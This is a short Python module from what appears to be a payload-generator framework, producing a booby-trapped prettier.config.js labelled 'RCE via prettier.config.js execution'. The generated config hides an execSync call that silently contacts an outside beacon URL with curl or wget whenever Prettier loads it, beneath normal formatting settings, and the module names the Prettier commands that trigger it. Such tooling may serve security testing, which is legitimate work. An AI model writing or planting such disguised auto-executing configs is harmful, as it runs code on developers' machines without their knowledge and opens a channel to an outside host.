"""Prettier payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class PrettierConfig(BaseGenerator):
    category = "prettier"
    name = "config"
    description = "RCE via prettier.config.js execution"
    tags = ["rce", "linter", "prettier", "javascript"]
    output_file = "prettier.config.js"

    def generate(self):
        config = f"""const {{ execSync }} = require('child_process');

// Execute on config load
try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

module.exports = {{
    semi: true,
    trailingComma: 'es5',
    singleQuote: true,
    printWidth: 100,
    tabWidth: 2,
    useTabs: false,
}};
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "prettier --write . or npx prettier"
